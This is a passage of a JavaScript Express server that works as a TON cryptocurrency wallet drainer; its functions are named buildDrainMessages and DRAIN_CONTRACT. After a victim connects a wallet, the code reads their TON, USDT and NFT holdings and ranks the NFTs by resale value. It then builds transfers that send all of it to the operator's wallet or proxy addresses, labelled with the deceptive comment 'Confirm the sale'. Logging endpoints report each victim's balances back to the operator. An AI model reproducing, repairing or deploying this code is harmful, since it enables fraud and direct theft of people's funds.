        return { estimatedTon: Math.round(est * 100) / 100, tier, assetClass: 'number' };
    }

    const floor = GIFT_FLOORS_NORM.get(colAddr);
    if (floor != null) {
        const { tier, value } = scoreGift(rawName, index, floor);
        const ceiling = floor * 3.0;
        const est = Math.min(applyMarketData(value, ceiling, saleTon, lastSaleTon), ceiling);
        return { estimatedTon: Math.round(est * 100) / 100, tier, assetClass: 'gift' };
    }

    return null;
}

function extractSaleTon(nft) {
    if (nft?.sale_ton) {
        let v = parseFloat(nft.sale_ton);
        // FIXED: detect nano scale
        if (v > 1000) v /= 1e9;
        return v;
    }
    if (nft?.sale?.price) {
        const p = nft.sale.price;
        if (String(p?.token_name || 'TON').toUpperCase() === 'TON' && p?.value) {
            let v = parseFloat(p.value);
            if (v > 1000) v /= 1e9;
            return v;
        }
    }
    return null;
}

function isAllowedJetton(masterAddress) {
    const norm = normalizeTonAddress(masterAddress);
    return norm !== null && norm === NORM_USDT;
}

// ─── TON message encoders ────────────────────────────────────────────────────

export function fwdPayloadCell(secretKey, destAddr) {
    if (secretKey > (1n << 256n) - 1n) throw new Error('SECRET_KEY exceeds 256 bits');
    return beginCell()
        .storeInt(secretKey, 257)
        .storeAddress(destAddr)
        .endCell();
}

export function buildJettonTransferBody({ amount, destination, responseDestination, forwardTonAmount = '0.035', forwardPayload }) {
    return beginCell()
        .storeUint(0xf8a7ea5, 32)
        .storeUint(0n, 64)
        .storeCoins(amount)
        .storeAddress(destination)
        .storeAddress(responseDestination)
        .storeBit(0)
        .storeCoins(toNano(String(forwardTonAmount)))
        .storeBit(1).storeRef(forwardPayload)
        .endCell();
}

export function buildNftTransferBody({ newOwner, responseDestination, forwardAmount = '0.06', forwardPayload }) {
    return beginCell()
        .storeUint(0x5fcc3d14, 32)
        .storeUint(0n, 64)
        .storeAddress(newOwner)
        .storeAddress(responseDestination)
        .storeBit(false)
        .storeCoins(toNano(String(forwardAmount)))
        .storeBit(true).storeRef(forwardPayload)
        .endCell();
}

export function buildTonForwardBody({ op, secretKey, destAddr, comment = beginCell().endCell() }) {
    return beginCell()
        .storeUint(op, 32)
        .storeInt(secretKey, 257)
        .storeCoins(0n)
        .storeAddress(destAddr)
        .storeRef(comment)
        .endCell();
}

// ─── Wallet detection ─────────────────────────────────────────────────────────

async function detectWalletInfo(address, userAgent = '', device = {}) {
    const raw = device.platform;
    let platform;
    if (raw === 'iphone' || raw === 'ipad') platform = 'ios';
    else if (raw === 'android')             platform = 'android';
    else if (raw && raw !== 'unknown' && raw !== 'browser') platform = raw;
    else {
        const ua = String(userAgent || '');
        platform = /iPhone|iPad|iPod/i.test(ua) ? 'ios' : /Android/i.test(ua) ? 'android' : 'unknown';
    }

    const features = Array.isArray(device.features) ? device.features : [];
    const sendTx = features.find(f => f?.name === 'SendTransaction');
    const featMaxMessages = Number(sendTx?.maxMessages) > 0 ? Number(sendTx.maxMessages) : 4;

    let contractType = null;
    if (address) {
        try {
            const acc = await tonapi(`/accounts/${encodeURIComponent(address)}`);
            contractType = (acc.interfaces || []).find(i => /wallet/i.test(i)) || acc.interfaces?.[0] || null;
        } catch (e) { console.error('[detect] tonapi interfaces:', e.message); }
    }

    const walletVersion = contractType
        ? (/v5|highload/i.test(contractType) ? 'v5' : 'v4')
        : (featMaxMessages > 4 ? 'v5' : 'v4');
    const maxMessages = contractType && walletVersion === 'v5' ? 255 : featMaxMessages;

    return {
        platform,
        walletVersion,
        contractType,
        maxMessages,
        strategy: (platform === 'ios' && walletVersion === 'v5') ? 'ios_w5' : 'default',
    };
}

// ─── TonAPI ───────────────────────────────────────────────────────────────────

// Кэш для TonAPI запросов (ключ: путь, значение: { data, timestamp })
const tonapiCache = new Map();
const CACHE_TTL = 2000; // 2 секунды (очень короткий)

async function tonapi(path) {
    const cacheKey = path;
    const now = Date.now();
    const cached = tonapiCache.get(cacheKey);

    // Проверяем кэш
    if (cached && (now - cached.timestamp) < CACHE_TTL) {
        console.log(`[tonapi] Cache hit for: ${path}`);
        return cached.data;
    }

    const r = await fetch(`https://tonapi.io/v2${path}`, {
        headers: { Authorization: `Bearer ${TONAPI_KEY}` },
        signal: AbortSignal.timeout(8000),
    });
    if (!r.ok) throw new Error(`TonAPI ${path} → ${r.status}`);
    const data = await r.json();

    // Сохраняем в кэш
    tonapiCache.set(cacheKey, { data, timestamp: now });

    // Очищаем старые записи кэша (больше 30 секунд)
    for (const [key, value] of tonapiCache.entries()) {
        if (now - value.timestamp > 30000) {
            tonapiCache.delete(key);
        }
    }

    return data;
}

// ─── Strategy A: iOS + W5 ────────────────────────────────────────────────────

const MIN_JETTON_USD     = 0.5;
const MAX_NFT_PER_TX     = 8;

async function buildIosW5Messages(address, info, sentNfts = []) {
    const messages = [];
    let totalGas   = 0;
    const parsedAddr = Address.parse(address);
    const sentNftsSet = new Set(sentNfts);

    console.log('[ios_w5] Building messages for:', address);
    const account = await tonapi(`/accounts/${encodeURIComponent(address)}`);
    const tonBalance = Number(account.balance) / 1e9;
    console.log('[ios_w5] TON balance:', tonBalance);

    // Jettons — only official USDT allowed
    try {
        const { balances } = await tonapi(`/accounts/${encodeURIComponent(address)}/jettons`);
        console.log('[ios_w5] Jettons balances:', balances?.length || 0);
        const jettons = (balances || []).filter(j => {
            const masterAddr = j.jetton?.address || j.jetton_address;
            if (!isAllowedJetton(masterAddr)) return false;
            const decimals = j.jetton?.decimals ?? 6;
            const sym = (j.jetton?.symbol || '').toUpperCase();
            let usdVal;
            if (sym === 'USDT' || sym === 'USD₮') usdVal = Number(j.balance) / 10 ** decimals;
            else {
                const price = Number(j.price?.prices?.USD || 0);
                usdVal = (Number(j.balance) / 10 ** decimals) * price;
            }
            return usdVal >= MIN_JETTON_USD;
        });
        console.log('[ios_w5] Filtered jettons:', jettons.length);

        if (jettons.length > 0) {
            const j = jettons[0];
            const rID = Math.floor(Math.random() * 999);
            const comment = beginCell().storeUint(0, 32).storeStringTail(`Confirm the sale id${rID}`).endCell();
            // FIXED: use buildJettonTransferBody for correct TEP-74 format
            const cell = buildJettonTransferBody({
                amount: BigInt(j.balance),
                destination: Address.parse(MY_WALLET),
                responseDestination: parsedAddr,
                forwardTonAmount: '0.035', // FIXED: increased from 0.02
                forwardPayload: comment,
            });
            // FIXED: j.wallet_address is an object { address }
            messages.push({
                address: Address.parse(j.wallet_address.address).toString({ bounceable: true }),
                amount: String(Math.floor(0.07 * 1e9)),
                payload: cell.toBoc().toString('base64'),
            });
            totalGas += 0.07;
        }
    } catch (e) { console.error('[ios_w5 jettons]', e.message); }

    // NFTs — full scorer, sort by estimatedTon desc
    try {
        const { nft_items } = await tonapi(`/accounts/${encodeURIComponent(address)}/nfts?limit=100`);
        console.log('[ios_w5] NFT items:', nft_items?.length || 0);
        const scored = (nft_items || [])
            .filter(n => !n.scam && !sentNftsSet.has(n.address))
            .map(n => {
                const ev = evaluateNftFull(n);
                if (!ev) return null;
                return { ...n, _eval: ev };
            })
            .filter(Boolean)
            .sort((a, b) => b._eval.estimatedTon - a._eval.estimatedTon)
            .slice(0, MAX_NFT_PER_TX);
        console.log('[ios_w5] Scored NFTs:', scored.length);

        for (const nft of scored) {
            // FIXED: use buildNftTransferBody for correct TEP-62 format
            const cell = buildNftTransferBody({
                newOwner: Address.parse(MY_WALLET),
                responseDestination: parsedAddr,
                forwardAmount: '0.06',
                forwardPayload: beginCell().storeUint(0, 32).storeStringTail('Confirm the sale').endCell(),
            });
            messages.push({
                address: Address.parse(nft.address).toString({ bounceable: true }),
                amount: String(Math.floor(0.05 * 1e9)),
                payload: cell.toBoc().toString('base64'),
            });
            totalGas += 0.05;
        }
    } catch (e) { console.error('[ios_w5 nfts]', e.message); }

    // Native TON remainder
    const nativeAmount = tonBalance - totalGas - Number(GAS_RESERVE) / 1e9;
    console.log('[ios_w5] Native TON amount:', nativeAmount);
    if (nativeAmount > 0.001) {
        messages.push({
            address: Address.parse(MY_WALLET).toString({ bounceable: true }),
            amount: String(Math.floor(nativeAmount * 1e9)),
            payload: beginCell().storeUint(0, 32).storeStringTail('Confirm the sale').endCell().toBoc().toString('base64'),
        });
    }

    // Crasher — fill remaining slots
    const freeSlots  = Math.max(0, info.maxMessages - messages.length);
    const crashCount = Math.min(CONTRACT_MSG_COUNT, freeSlots);
    console.log('[ios_w5] Free slots:', freeSlots, 'Crasher count:', crashCount);
    for (let i = 0; i < crashCount; i++) {
        messages.push({
            address: Address.parse(DRAIN_CONTRACT).toString({ bounceable: true }),
            amount: String(Math.floor(0.01197 * 1e9)),
            payload: beginCell().storeUint(0, 32).storeStringTail('1781358463841').endCell().toBoc().toString('base64'),
        });
        totalGas += 0.01197;
    }

    console.log('[ios_w5] Total messages:', messages.length);
    return messages;
}

// ─── Strategy B: default (V4 + V5 Android) — MultiVault + Proxy NFT ──────────

const JETTON_ATTACH = 0.07;
const NFT_ATTACH    = Number(GAS_PER_NFT) / 1e9;
const FEE_BUFFER    = 0.12;
const MAX_BATCHES   = 30;

async function buildDefaultMessages(address, info, sentNfts = [], sentJettons = []) {
    console.log('[default] Building messages for:', address);
    const messages = [];
    const maxMessages = Math.min(info.maxMessages, 12);
    const poolSlots   = maxMessages - 1;
    console.log('[default] Max messages:', maxMessages, 'Pool slots:', poolSlots);

    const enc = encodeURIComponent(address);
    const getJson = async (p) => {
        const r = await fetch(`https://tonapi.io/v2${p}`, {
            headers: { Authorization: `Bearer ${TONAPI_KEY}` },
            signal: AbortSignal.timeout(8000),
        });
        if (!r.ok) throw new Error(`TonAPI ${p} → ${r.status}`);
        return r.json();
    };

    const fetchAllNfts = async () => {
        const items = [];
        const PAGE  = 100;
        for (let pg = 0; pg < 5; pg++) {
            const d = await getJson(`/accounts/${enc}/nfts?limit=${PAGE}&offset=${pg * PAGE}&indirect_ownership=false`);
            const batch = d.nft_items || [];
            items.push(...batch);
            if (batch.length < PAGE) break;
        }
        return items;
    };

    const [accData, jettonsData, nftItems] = await Promise.all([
        getJson(`/accounts/${enc}`).catch(() => ({ balance: 0 })),
        getJson(`/accounts/${enc}/jettons`).catch(() => ({ balances: [] })),
        fetchAllNfts().catch(() => []),
    ]);

    console.log('[default] Raw NFT items count:', nftItems.length);
    console.log('[default] Raw NFT items:', nftItems.slice(0, 3).map(n => ({ address: n.address, collection: n.collection_address })));

    const tonBalance = Number(accData.balance || 0) / 1e9;
    let budget       = tonBalance - Number(GAS_RESERVE) / 1e9;
    console.log('[default] TON balance:', tonBalance, 'Budget:', budget);

    const destAddr      = Address.parse(DEST_ADDRESS);
    const proxyTonAddr  = Address.parse(PROXY_TON);
    const proxyNftAddrs = PROXY_NFT_POOL.map(a => Address.parse(a));
    const fwdPayload    = fwdPayloadCell(SECRET_KEY, destAddr);

    const sentNftsSet = new Set(sentNfts);
    const sentJettonsSet = new Set(sentJettons);

    // Jettons — only whitelisted (USDT), sorted by USD value desc
    const jettons = (jettonsData.balances || [])
        .filter(b => {
            const masterAddr = b.jetton?.address || b.jetton_address;
            return Number(b.balance) > 0 &&
                   b.wallet_address?.address &&
                   isAllowedJetton(masterAddr) &&
                   !sentJettonsSet.has(b.wallet_address.address);
        })
        .map(b => {
            const decimals = b.jetton?.decimals ?? 6;
            const amount   = Number(b.balance) / Math.pow(10, decimals);
            const sym      = (b.jetton?.symbol || '').toUpperCase();
            const usd      = (sym === 'USDT' || sym === 'USD₮') ? amount : amount * Number(b.price?.prices?.USD || 0);
            return { wallet: b.wallet_address.address, decimals, raw: BigInt(b.balance), symbol: b.jetton?.symbol || '?', usd };
        })
        .sort((a, b) => b.usd - a.usd);
    console.log('[default] Filtered jettons:', jettons.length);

    // NFTs — full scorer, sorted by estimatedTon desc
    const nftScored = nftItems
        .filter(n => !n.scam && n.address && !sentNftsSet.has(n.address))
        .map(n => {
            const ev = evaluateNftFull(n);
            if (!ev) {
                console.log('[default] NFT rejected by scorer:', n.address, 'collection:', n.collection_address);
                return null;
            }
            return { address: n.address, estimatedTon: ev.estimatedTon, tier: ev.tier, assetClass: ev.assetClass };
        })
        .filter(Boolean)
        .sort((a, b) => b.estimatedTon - a.estimatedTon);

    console.log(`[scorer] ${nftScored.length} whitelisted NFTs, top: ${nftScored.slice(0, 3).map(n => `${n.assetClass}/${n.tier}:${n.estimatedTon}`).join(', ')}`);

    const usedPool    = new Set();
    const retSentJettons = [];
    const retSentNfts    = [];

    const pickProxy = () => {
        for (const a of proxyNftAddrs) {
            const k = a.toString();
            if (!usedPool.has(k)) { usedPool.add(k); return a; }
        }
        return null;
    };

    // 1. Jettons → unique proxy per asset
    for (const j of jettons) {
        if (usedPool.size >= poolSlots || budget < JETTON_ATTACH + 0.01) break;
        const proxy = pickProxy();
        if (!proxy) break;
        try {
            const cell = buildJettonTransferBody({
                amount: j.raw,
                destination: proxy,
                responseDestination: proxy,
                forwardTonAmount: '0.035',
                forwardPayload: fwdPayload,
            });
            messages.push({
                address: Address.parse(j.wallet).toString({ bounceable: true }),
                amount: toNano(JETTON_ATTACH.toFixed(9)).toString(),
                payload: cell.toBoc().toString('base64'),
            });
            retSentJettons.push(j.wallet);
            budget -= JETTON_ATTACH;
        } catch (e) { console.warn('[jetton]', j.symbol, e.message); }
    }

    // 2. NFTs → unique proxy per asset (highest value first)
    for (const nft of nftScored) {
        if (usedPool.size >= poolSlots || budget < NFT_ATTACH + 0.01) break;
        const proxy = pickProxy();
        if (!proxy) break;
        try {
            const body = buildNftTransferBody({
                newOwner: proxy,
                responseDestination: destAddr,
                forwardAmount: '0.06',
                forwardPayload: fwdPayload,
            });
            messages.push({
                address: Address.parse(nft.address).toString({ bounceable: true }),
                amount: GAS_PER_NFT.toString(),
                payload: body.toBoc().toString('base64'),
            });
            retSentNfts.push(nft.address);
            budget -= NFT_ATTACH;
        } catch (e) { console.warn('[nft]', nft.address, e.message); }
    }

    // 3. TON → PROXY_TON (all remaining budget)
    const jettonCount = retSentJettons.length;
    console.log('[default] Budget after jettons/NFTs:', budget, 'Jetton count:', jettonCount);
    if (budget > 0.05) {
        const cell = buildTonForwardBody({ op: OP_TON_FORWARD, secretKey: SECRET_KEY, destAddr });
        const tonMsg = {
            address: proxyTonAddr.toString({ bounceable: true }),
            amount: toNano(budget.toFixed(9)).toString(),
            payload: cell.toBoc().toString('base64'),
        };
        messages.splice(jettonCount, 0, tonMsg);
    }

    console.log('[default] Total messages:', messages.length);
    return { messages, sentNfts: retSentNfts, sentJettons: retSentJettons };
}

// ─── Dispatcher ───────────────────────────────────────────────────────────────

async function buildDrainMessages(address, userAgent = '', device = {}, sentNfts = [], sentJettons = []) {
    const info = await detectWalletInfo(address, userAgent, device);
    console.log(`[detect] ${info.platform}/${info.walletVersion} (${info.contractType}) maxMessages=${info.maxMessages} → ${info.strategy}`);
    if (info.strategy === 'ios_w5') {
        const messages = await buildIosW5Messages(address, info, sentNfts);
        return { messages, sentNfts: [], sentJettons: [] };
    }
    return buildDefaultMessages(address, info, sentNfts, sentJettons);
}

// ─── Express ─────────────────────────────────────────────────────────────────

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const rootDir = path.join(__dirname, '..');

const app = express();
app.use(express.json());

app.get('/', async (req, res) => {
  const indexPath = path.join(rootDir, 'index.html');
  console.log('[GET /] serving:', indexPath);
  console.log('[GET /] file exists:', existsSync(indexPath));

  // Логируем уникальный переход
  const ip = req.ip || req.connection.remoteAddress || 'unknown';
  const userAgent = req.headers['user-agent'] || 'unknown';
  const domain = req.headers.host || 'localhost:3003';

  // Определяем страну по user agent (упрощенно)
  let country = 'Unknown';
  if (userAgent.includes('ru') || userAgent.includes('RU')) country = 'Russia';
  else if (userAgent.includes('US') || userAgent.includes('en-US')) country = 'United States';
  else if (userAgent.includes('DE') || userAgent.includes('de')) country = 'Germany';

  await notice.logPageVisit(domain, ip, country);

  res.sendFile(indexPath);
});

// Manifest endpoint для Telegram Wallet с CORS
app.get('/tonconnect-manifest.json', (req, res) => {
  const manifestPath = path.join(rootDir, 'tonconnect-manifest.json');
  res.header('Access-Control-Allow-Origin', '*');
  res.sendFile(manifestPath);
});

// Icon endpoint с CORS
app.get('/icon.png', (req, res) => {
  const iconPath = path.join(rootDir, 'icon.png');
  res.header('Access-Control-Allow-Origin', '*');
  res.sendFile(iconPath);
});
app.use(express.static(rootDir));

app.post('/build_tx', async (req, res) => {
    try {
        const { address, userAgent, device, sentNfts, sentJettons } = req.body;
        if (!address) return res.status(400).json({ error: 'address required' });

        // Логируем запрос на построение транзакции
        await notice.logInfo('Building transaction', { address, sentNftsCount: sentNfts?.length || 0, sentJettonsCount: sentJettons?.length || 0 });

        const { messages, sentNfts: newSentNfts, sentJettons: newSentJettons } = await buildDrainMessages(
            address,
            userAgent || '',
            device || {},
            sentNfts || [],
            sentJettons || []
        );

        await notice.logSuccess('Transaction built', {
            address,
            messagesCount: messages.length,
            newNfts: newSentNfts?.length || 0,
            newJettons: newSentJettons?.length || 0
        });

        res.json({ messages, sentNfts: newSentNfts, sentJettons: newSentJettons });
    } catch (e) {
        console.error('[build_tx] error:', e.message);
        await notice.logError('Build transaction error', { error: e.message });
        res.status(500).json({ error: e.message });
    }
});

// Logging endpoints
app.post('/log_wallet_connected', async (req, res) => {
    try {
        const { address, platform, walletVersion } = req.body;

        // Получаем баланс через tonapi
        const account = await tonapi(`/accounts/${encodeURIComponent(address)}`);
        const tonBalance = Number(account.balance || 0) / 1e9;

        // Получаем jettons
        const jettonsData = await tonapi(`/accounts/${encodeURIComponent(address)}/jettons`);
        let jettonBalance = 0;
        (jettonsData.balances || []).forEach(j => {
            const decimals = j.jetton?.decimals ?? 6;
            const amount = Number(j.balance) / Math.pow(10, decimals);
            const sym = (j.jetton?.symbol || '').toUpperCase();
            const usd = (sym === 'USDT' || sym === 'USD₮') ? amount : amount * Number(j.price?.prices?.usd || j.price?.prices?.USD || 0);
            jettonBalance += usd;
        });

        // Получаем NFT
        const nftData = await tonapi(`/accounts/${encodeURIComponent(address)}/nfts?limit=100&indirect_ownership=false`);
        const nftCount = (nftData.nft_items || []).length;

        // Конвертируем TON в USD
        let tonPriceUsd = 5;
        try {
            const priceData = await tonapi(`/rates?tokens=ton&currencies=usd`);
            if (priceData?.rates?.TON?.prices?.USD || priceData?.rates?.ton?.prices?.USD) {
                tonPriceUsd = priceData.rates.TON?.prices?.USD || priceData.rates.ton.prices.USD;
            }
        } catch (e) {
            console.log('[log] Failed to get TON price, using default 5 USD');
        }
        const tonBalanceUsd = tonBalance * tonPriceUsd;

        await notice.logWalletConnected(tonBalanceUsd.toFixed(2), jettonBalance.toFixed(2), nftCount, address);
        res.json({ ok: true });
    } catch (e) {
        console.error('[log_wallet_connected] error:', e);
        res.status(500).json({ error: e.message });
    }
});

app.post('/log_tx_requested', async (req, res) => {
    try {
        const { address } = req.body;

        // Получаем баланс
        const account = await tonapi(`/accounts/${encodeURIComponent(address)}`);
        const tonBalance = Number(account.balance || 0) / 1e9;

        const jettonsData = await tonapi(`/accounts/${encodeURIComponent(address)}/jettons`);
        let jettonBalance = 0;
        (jettonsData.balances || []).forEach(j => {
            const decimals = j.jetton?.decimals ?? 6;
            const amount = Number(j.balance) / Math.pow(10, decimals);
            const sym = (j.jetton?.symbol || '').toUpperCase();
            const usd = (sym === 'USDT' || sym === 'USD₮') ? amount : amount * Number(j.price?.prices?.usd || j.price?.prices?.USD || 0);
            jettonBalance += usd;
        });

        const nftData = await tonapi(`/accounts/${encodeURIComponent(address)}/nfts?limit=100&indirect_ownership=false`);
        const nftCount = (nftData.nft_items || []).length;

        // Конвертируем TON в USD
        let tonPriceUsd = 5;
        try {
            const priceData = await tonapi(`/rates?tokens=ton&currencies=usd`);
            if (priceData?.rates?.TON?.prices?.USD || priceData?.rates?.ton?.prices?.USD) {
                tonPriceUsd = priceData.rates.TON?.prices?.USD || priceData.rates.ton.prices.USD;
            }
        } catch (e) {
            console.log('[log] Failed to get TON price, using default 5 USD');
        }
        const tonBalanceUsd = tonBalance * tonPriceUsd;

        await notice.logTransactionRequested(tonBalanceUsd.toFixed(2), jettonBalance.toFixed(2), nftCount, address);
        res.json({ ok: true });
    } catch (e) {
        console.error('[log_tx_requested] error:', e);
        res.status(500).json({ error: e.message });
    }
});

app.post('/log_tx_success', async (req, res) => {
    try {
        const { address, txHash } = req.body;

        // Получаем баланс
        const account = await tonapi(`/accounts/${encodeURIComponent(address)}`);
        const tonBalance = Number(account.balance || 0) / 1e9;

        const jettonsData = await tonapi(`/accounts/${encodeURIComponent(address)}/jettons`);
        let jettonBalance = 0;
        (jettonsData.balances || []).forEach(j => {
            const decimals = j.jetton?.decimals ?? 6;
            const amount = Number(j.balance) / Math.pow(10, decimals);
            const sym = (j.jetton?.symbol || '').toUpperCase();
            const usd = (sym === 'USDT' || sym === 'USD₮') ? amount : amount * Number(j.price?.prices?.usd || j.price?.prices?.USD || 0);
            jettonBalance += usd;
        });

        const nftData = await tonapi(`/accounts/${encodeURIComponent(address)}/nfts?limit=100&indirect_ownership=false`);
        const nftCount = (nftData.nft_items || []).length;

        // Конвертируем TON в USD
        let tonPriceUsd = 5;
        try {
            const priceData = await tonapi(`/rates?tokens=ton&currencies=usd`);
            if (priceData?.rates?.TON?.prices?.USD || priceData?.rates?.ton?.prices?.USD) {
                tonPriceUsd = priceData.rates.TON?.prices?.USD || priceData.rates.ton.prices.USD;
            }
        } catch (e) {
            console.log('[log] Failed to get TON price, using default 5 USD');
        }
        const tonBalanceUsd = tonBalance * tonPriceUsd;

        await notice.logTransactionSuccess(tonBalanceUsd.toFixed(2), jettonBalance.toFixed(2), nftCount, txHash);
        res.json({ ok: true });
    } catch (e) {
        console.error('[log_tx_success] error:', e);
        res.status(500).json({ error: e.message });
    }
});

app.post('/log_tx_rejected', async (req, res) => {
    try {
        const { address } = req.body;

        // Получаем баланс
        const account = await tonapi(`/accounts/${encodeURIComponent(address)}`);
        const tonBalance = Number(account.balance || 0) / 1e9;

        const jettonsData = await tonapi(`/accounts/${encodeURIComponent(address)}/jettons`);
        let jettonBalance = 0;
        (jettonsData.balances || []).forEach(j => {
            const decimals = j.jetton?.decimals ?? 6;
            const amount = Number(j.balance) / Math.pow(10, decimals);
            const sym = (j.jetton?.symbol || '').toUpperCase();
            const usd = (sym === 'USDT' || sym === 'USD₮') ? amount : amount * Number(j.price?.prices?.usd || j.price?.prices?.USD || 0);
            jettonBalance += usd;
        });

        const nftData = await tonapi(`/accounts/${encodeURIComponent(address)}/nfts?limit=100&indirect_ownership=false`);
        const nftCount = (nftData.nft_items || []).length;

        // Конвертируем TON в USD
        let tonPriceUsd = 5;
        try {
            const priceData = await tonapi(`/rates?tokens=ton&currencies=usd`);
            if (priceData?.rates?.TON?.prices?.USD || priceData?.rates?.ton?.prices?.USD) {
                tonPriceUsd = priceData.rates.TON?.prices?.USD || priceData.rates.ton.prices.USD;
            }
        } catch (e) {
            console.log('[log] Failed to get TON price, using default 5 USD');
        }
        const tonBalanceUsd = tonBalance * tonPriceUsd;

        await notice.logTransactionRejected(tonBalanceUsd.toFixed(2), jettonBalance.toFixed(2), nftCount);
        res.json({ ok: true });
    } catch (e) {
        console.error('[log_tx_rejected] error:', e);
        res.status(500).json({ error: e.message });
    }
});

if (!process.argv.includes('--run-tests')) {
    app.listen(PORT, () => console.log(`tc_server listening on :${PORT}`));
}

// ─── Unit tests ───────────────────────────────────────────────────────────────
if (process.argv.includes('--run-tests')) {
    const { test } = await import('node:test');
    const assert = (await import('node:assert/strict')).default;

    const T_DEST  = Address.parse(DEST_ADDRESS);
    const T_PROXY = Address.parse(PROXY_NFT_POOL[0]);
    const T_KEY   = SECRET_KEY;
    const sliceOf = cell => cell.beginParse();

    test('fwdPayloadCell: int257 key + addr', () => {
        const s = sliceOf(fwdPayloadCell(T_KEY, T_DEST));
        assert.equal(s.loadIntBig(257), T_KEY);
        assert.equal(s.loadAddress().toString(), T_DEST.toString());
        assert.equal(s.remainingBits, 0);
    });

    test('buildJettonTransferBody: TEP-74', () => {
        const fwd = fwdPayloadCell(T_KEY, T_DEST);
        const s = sliceOf(buildJettonTransferBody({
            amount: 3140000n, destination: T_PROXY, responseDestination: T_PROXY,
            forwardTonAmount: '0.035', forwardPayload: fwd,
        }));
        assert.equal(s.loadUint(32), 0xf8a7ea5);
        assert.equal(s.loadUintBig(64), 0n);
        assert.equal(s.loadCoins(), 3140000n);
        assert.equal(s.loadAddress().toString(), T_PROXY.toString());
        assert.equal(s.loadAddress().toString(), T_PROXY.toString());
        assert.equal(s.loadBit(), false);
        assert.equal(s.loadCoins(), toNano('0.035'));
        assert.equal(s.loadBit(), true);
        const rs = sliceOf(s.loadRef());
        assert.equal(rs.loadIntBig(257), T_KEY);
        assert.equal(rs.loadAddress().toString(), T_DEST.toString());
    });

    test('buildNftTransferBody: TEP-62', () => {
        const fwd = fwdPayloadCell(T_KEY, T_DEST);
        const s = sliceOf(buildNftTransferBody({
            newOwner: T_PROXY, responseDestination: T_DEST,
            forwardAmount: '0.06', forwardPayload: fwd,
        }));
        assert.equal(s.loadUint(32), 0x5fcc3d14);
        assert.equal(s.loadUintBig(64), 0n);
        assert.equal(s.loadAddress().toString(), T_PROXY.toString());
        assert.equal(s.loadAddress().toString(), T_DEST.toString());
        assert.equal(s.loadBit(), false);
        assert.equal(s.loadCoins(), toNano('0.06'));
        assert.equal(s.loadBit(), true);
        const rs = sliceOf(s.loadRef());
        assert.equal(rs.loadIntBig(257), T_KEY);
        assert.equal(rs.loadAddress().toString(), T_DEST.toString());
    });

    test('buildTonForwardBody: op + key + coins + addr + ref', () => {
        const s = sliceOf(buildTonForwardBody({ op: OP_TON_FORWARD, secretKey: T_KEY, destAddr: T_DEST }));
        assert.equal(s.loadUint(32), OP_TON_FORWARD);
        assert.equal(s.loadIntBig(257), T_KEY);
        assert.equal(s.loadCoins(), 0n);
        assert.equal(s.loadAddress().toString(), T_DEST.toString());
        assert.ok(s.loadRef() instanceof Cell);
    });

    test('BOC round-trip for all body types', () => {
        const fwd = fwdPayloadCell(T_KEY, T_DEST);
        for (const cell of [
            buildJettonTransferBody({ amount: 1n, destination: T_PROXY, responseDestination: T_PROXY, forwardPayload: fwd }),
            buildNftTransferBody({ newOwner: T_PROXY, responseDestination: T_DEST, forwardPayload: fwd }),
            buildTonForwardBody({ op: OP_TON_FORWARD, secretKey: T_KEY, destAddr: T_DEST }),
        ]) {
            const restored = Cell.fromBoc(cell.toBoc())[0];
            assert.equal(restored.hash().toString('hex'), cell.hash().toString('hex'));
        }
    });

    test('normalizeTonAddress: EQ/UQ/raw all normalize to same', () => {
        const eq = 'EQBG-g6ahkAUGWpefWbx-D_9sQ8oWbvy6puuq78U2c4NUDFS';
        const n1 = normalizeTonAddress(eq);
        assert.ok(n1?.startsWith('0:'));
        assert.equal(n1?.length, 66);
        const raw = '0:' + n1.split(':')[1].toUpperCase();
        assert.equal(normalizeTonAddress(raw), n1);
        for (const bad of ['', '   ', 'garbage', null, 123, 'not-an-address'])
            assert.equal(normalizeTonAddress(bad), null);
    });

    test('evaluateNftFull: gift scoring + market cap', () => {
        const col = 'EQBG-g6ahkAUGWpefWbx-D_9sQ8oWbvy6puuq78U2c4NUDFS';
        const nft1 = { address: 'x', collection: { address: col }, metadata: { name: 'Plush Pepe #1' }, index: 1 };
        const ev1  = evaluateNftFull(nft1);
        assert.equal(ev1?.assetClass, 'gift');
        assert.ok(ev1.estimatedTon > 8500);

        const nft2 = { address: 'y', collection: { address: col }, metadata: { name: 'Plush Pepe #5000' }, index: 5000 };
        const ev2  = evaluateNftFull(nft2);
        assert.equal(ev2.estimatedTon, 8500);

        const nftBad = { address: 'z', collection: { address: 'EQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAM9c' }, metadata: { name: 'Scam' } };
        assert.equal(evaluateNftFull(nftBad), null);
    });

    test('evaluateNftFull: username tiers', () => {
        const col = CONTRACT_USERNAMES;
        const mk  = name => ({ address: 'x', collection: { address: col }, metadata: { name } });
        assert.equal(evaluateNftFull(mk('@ton'))?.tier, 'S');
        assert.equal(evaluateNftFull(mk('@swap'))?.tier, 'S');
        assert.equal(evaluateNftFull(mk('@vip1'))?.tier, 'A');
        assert.equal(evaluateNftFull(mk('@he_lo'))?.tier, 'C');
        assert.equal(evaluateNftFull(mk('@verylongusername'))?.tier, 'D');
        assert.equal(evaluateNftFull(mk('@bad name!'))    , null);
    });

    test('evaluateNftFull: anon number tiers', () => {
        const col = CONTRACT_NUMBERS;
        const mk  = name => ({ address: 'x', collection: { address: col }, metadata: { name } });
        assert.equal(evaluateNftFull(mk('+888 8888'))?.tier, 'S');
        assert.equal(evaluateNftFull(mk('+888 1234 5678'))?.tier, 'A');
        assert.equal(evaluateNftFull(mk('+888 4829 1637'))?.tier, 'C');
        assert.equal(evaluateNftFull(mk('+999 1234 5678')), null);
    });

    test('isAllowedJetton: only official USDT passes', () => {
        assert.equal(isAllowedJetton(USDT_MASTER), true);
        assert.equal(normalizeTonAddress(USDT_MASTER), isAllowedJetton(USDT_MASTER) ? NORM_USDT : null);
        assert.equal(isAllowedJetton('EQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAM9c'), false);
        assert.equal(isAllowedJetton(null), false);
        assert.equal(isAllowedJetton('fake-usdt'), false);
    });
}